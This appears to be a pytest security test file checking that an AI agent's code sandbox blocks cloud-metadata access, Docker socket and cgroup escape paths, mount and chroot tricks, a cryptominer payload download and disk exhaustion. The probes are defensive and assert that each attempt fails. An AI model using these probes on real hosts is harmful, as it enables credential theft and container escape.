"""Mandatory test 5 — malicious execution: host filesystem, cloud metadata,
private networks, host loopback and the container runtime socket.
"""
from __future__ import annotations

import pytest

from helpers import call_tool, code_probe


@pytest.mark.asyncio
async def test_network_egress_is_off(runtime, sandbox_manager):
    session_id = await runtime()
    result = await call_tool(sandbox_manager, session_id, "run_python", code_probe("""
import socket

def probe(host, port):
    try:
        with socket.create_connection((host, port), timeout=3):
            return 'OPEN'
    except OSError as exc:
        return 'BLOCKED(%s)' % (exc.strerror or exc.__class__.__name__)

targets = [('metadata ipv4 link-local', '169.254.169.254', 80),
           ('metadata google', 'metadata.google.internal', 80),
           ('host loopback api', '127.0.0.1', 8000),
           ('docker bridge gw', '172.17.0.1', 2375),
           ('private 10/8', '10.0.0.1', 80),
           ('private 192.168', '192.168.1.1', 22),
           ('public dns', '8.8.8.8', 53),
           ('internet', '1.1.1.1', 443)]
for label, host, port in targets:
    print('%s -> %s' % (label, probe(host, port)))
"""))
    stdout = result["stdout"]
    assert "OPEN" not in stdout, stdout
    for label in ("metadata ipv4 link-local", "host loopback api", "docker bridge gw",
                  "private 10/8", "internet"):
        assert label in stdout, stdout


@pytest.mark.asyncio
async def test_no_http_egress_library(runtime, sandbox_manager):
    """Even a well-behaved HTTP client cannot reach the AI API or the metadata service."""
    session_id = await runtime()
    result = await call_tool(sandbox_manager, session_id, "run_python", code_probe("""
import urllib.request
try:
    urllib.request.urlopen('http://169.254.169.254/latest/meta-data/', timeout=3).read(10)
    print('FETCHED')
except Exception as exc:
    print('BLOCKED=%s' % exc.__class__.__name__)
"""))
    assert "FETCHED" not in result["stdout"], result["stdout"]


@pytest.mark.asyncio
async def test_runtime_socket_and_host_paths_unreachable(runtime, sandbox_manager):
    session_id = await runtime()
    result = await call_tool(sandbox_manager, session_id, "run_python", code_probe("""
import os, socket
paths = ['/var/run/docker.sock', '/run/docker.sock', '/proc/sys/kernel/modprobe',
         '/sys/fs/cgroup/release_agent', '/host', '/mnt/host']
for p in paths:
    print('exists %s=%s' % (p, os.path.exists(p)))
s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
try:
    s.connect('/var/run/docker.sock')
    print('SOCKET=CONNECTED')
except OSError as exc:
    print('SOCKET=BLOCKED')
finally:
    s.close()
"""))
    stdout = result["stdout"]
    assert "SOCKET=CONNECTED" not in stdout, stdout
    for path in ("/var/run/docker.sock", "/run/docker.sock", "/host", "/mnt/host"):
        assert f"exists {path}=False" in stdout, stdout


@pytest.mark.asyncio
async def test_escape_primitives_are_unavailable(runtime, sandbox_manager):
    """cgroup escape and mount tricks must all fail inside the sandbox."""
    session_id = await runtime()
    result = await call_tool(sandbox_manager, session_id, "run_python", code_probe("""
import os, subprocess

def errno_of(fn, *args):
    try:
        fn(*args)
        return 'OK'
    except OSError as exc:
        return 'E%s' % exc.errno

print('mount=%s' % errno_of(os.mount, 'tmpfs', '/workspace/temp/escape', 'tmpfs'))
print('chroot=%s' % errno_of(os.chroot, '/'))
out = subprocess.run(['umount', '/proc'], capture_output=True, text=True)
print('umount_rc=%d' % out.returncode)
"""))
    stdout = result["stdout"]
    assert "mount=OK" not in stdout, stdout
    assert "chroot=OK" not in stdout, stdout
    assert "umount_rc=0" not in stdout, stdout


@pytest.mark.asyncio
async def test_malware_and_miner_cannot_fetch_payloads(runtime, sandbox_manager):
    session_id = await runtime()
    result = await call_tool(sandbox_manager, session_id, "run_python", code_probe("""
import socket, urllib.request
try:
    urllib.request.urlopen('http://example.com/xmrig.tar.gz', timeout=3)
    print('DOWNLOAD=OK')
except Exception:
    print('DOWNLOAD=BLOCKED')
try:
    socket.getaddrinfo('pool.example-mining.test', 3333)
    print('DNS=OK')
except Exception:
    print('DNS=BLOCKED')
"""))
    stdout = result["stdout"]
    assert "DOWNLOAD=OK" not in stdout and "DNS=OK" not in stdout, stdout


@pytest.mark.asyncio
async def test_workspace_quota_is_enforced(runtime, sandbox_manager):
    """A session cannot fill the host disk: the per-session workspace cap bites first."""
    session_id = await runtime(workspace_mb=1)
    payload = "A" * (600 * 1024)
    first = await call_tool(sandbox_manager, session_id, "write_file",
                            {"path": "outputs/a.txt", "content": payload})
    assert first["ok"], first
    second = await call_tool(sandbox_manager, session_id, "write_file",
                             {"path": "outputs/b.txt", "content": payload})
    assert not second["ok"], second
    assert "đã đầy" in second["error"], second

    # Code executed by the agent is capped per file too (the container's fsize ulimit).
    hog = await call_tool(sandbox_manager, session_id, "run_python", code_probe(
        "with open('outputs/big.bin', 'wb') as handle:\n"
        "    for _ in range(200):\n"
        "        handle.write(b'0' * (1024 * 1024))\n"
        "print('WROTE_ALL')\n"
    ))
    assert "WROTE_ALL" not in hog["stdout"], hog
    assert hog["ok"] is False or hog["_exit_code"] != 0, hog
